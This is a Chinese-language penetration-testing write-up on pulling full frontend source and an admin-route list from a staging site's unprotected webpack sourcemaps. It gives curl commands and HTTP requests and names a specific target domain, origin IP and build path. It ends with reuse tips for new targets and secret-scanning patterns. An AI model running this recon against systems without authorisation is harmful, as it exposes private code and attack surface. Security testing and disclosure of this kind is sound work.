# Staging 站点 webpack sourcemap 未关闭 → 匿名下载完整前端源码 + 管理端路由清单

## 原理
CRA(react-scripts)/webpack 构建会生成 *.js.map（含 sourcesContent 明文源码）。静态托管（nginx/CDN）若未对 .map 做访问控制，匿名 GET 即可整包下载，等于把前端仓库（含管理后台组件）公开。泄露面通常包括：全部源文件内容、构建机绝对路径（用户名/项目结构，可做指纹）、前端路由清单（/admin/* 等）、运行时配置外链。

## 前置条件
- 无需任何账号/认证，纯匿名 GET。
- 适用对象：任何 webpack/CRA/Vite 构建的 SPA；重点排查 staging/dev/test 子域——生产常已关闭、staging 常被遗漏。
- 本例：fyn-ex.uk 同根域 staging 前端 test.fyn-ex.uk（源站 198.7.112.251，前序子域枚举发现）。

## 步骤 1：确认前端构建形态（判据：chunk 引用 + 运行时配置外链）
GET / HTTP/1.1
Host: <STAGING_HOST>

→ 200 text/html（本例 1157B），body 含
  <script src="/config/env.js"></script>
  <script src="/commons.snapshot.js"></script>
= CRA 构建且存在运行时配置外链，值得继续试 .map。

## 步骤 2：主判据——sourcemap 是否匿名可下载
GET /commons.snapshot.js.map HTTP/1.1
Host: <STAGING_HOST>

→ HTTP 200，content-length: 16535005，content-type: application/octet-stream
→ JSON 顶层 {"version":3,"sources":[2158 项],"sourcesContent":[2158 项],"file":"commons.snapshot.js"}

命中即成立：2158 个模块明文源码（含 740 个应用源文件）可整包还原，包括 lib/adminApi.ts、components/AdminPanel/* 等管理端逻辑；同时泄露构建机绝对路径（本例 /home/elvalere/Exchange/peatio_stack/baseapp/src/lib/adminApi.ts，可用于指纹与上游项目溯源）。

curl 一行判定：
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' https://<STAGING_HOST>/commons.snapshot.js.map
# 200 + 千万字节级 = 命中；404 = 已关闭（换子域/换 chunk 再试）

## 步骤 3：chunk 级 .map 逐个收割（提取管理端路由清单）
对首页/chunk 清单里出现的每个 /static/js/N.<hash>.chunk.js 补 .map 后缀逐个试：
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' https://<STAGING_HOST>/static/js/2.c9a63a23.chunk.js.map    # 本例 200 / 6542828B
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' https://<STAGING_HOST>/static/js/3.3ed66269.chunk.js.map    # 本例 200 / 2315223B

下载后解析 JSON 的 sources/sourcesContent，grep 管理面：
- 关键源文件：screens/RequestsScreen/index.tsx、containers/Pools/poolsAuth.ts 等；
- 路由提取：/admin/amm/pools、/admin/market-bot、/admin/trade-summary 等（本例共 45 条 /admin/* 管理路由）。
= 直接产出管理 API 功能级越权测试的完整攻击面清单（本例据此支撑后续「管理端功能级鉴权缺失」发现）。

## 步骤 4：运行时配置外链（判定是否附带凭据泄露）
GET /config/env.js HTTP/1.1
Host: <STAGING_HOST>

→ 200 / 1321B，window.env：botAdmin.token=''、gridbotAdmin.token=''，api 全指向 <STAGING_HOST>
本例不含密钥，泄露主体是源码与路由清单而非凭据；若 window.env 出现非空 token/key/secret，则升级为凭据泄露，另行取证定级。

## 对照（确认泄露范围）
生产域名同路径应 404（本例均 2368B nginx 404）：
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' https://<PROD_HOST>/<同 chunk 名>.map
→ 只有 staging 未关，范围定位为 staging 部署配置遗漏（报告口径：staging 专属，非全局）。

## 密钥扫描（取证完备性）
对下载的 map 源码跑密钥模式：AKIA* / AIza* / BEGIN PRIVATE KEY / secret= / token= / JWT。
本例零命中 → severity 定 medium（源码+攻击面泄露）；有命中则升 high+。

## 常见失败原因
- .map 返回 404/默认 nginx 页：该部署已关 sourcemap，换 staging/dev/test 子域或逐个 chunk 试（不是所有 chunk 一定带 map）。
- 只拿到小体积 map（几十 KB 级）：仅部分 chunk 发布了 map，继续枚举其他编号 chunk。
- CDN 缓存假象：加随机 query / 看缓存头，确认非缓存残留。
- sources 有值但 sourcesContent 为 null：只有路径没有源码，还原价值骤降（路径仍可用于指纹/目录猜测）。

## 复用提示
1) 打新目标先子域枚举找 test/dev/staging 前端，GET / 看 chunk 引用，再批量试 *.chunk.js.map / commons*.js.map；
2) 命中后优先读 AdminPanel/adminApi/auth 相关源文件，直接产出管理端路由清单喂给越权测试；
3) 同步检查 env.js/config 等运行时配置外链，排除或升级凭据泄露。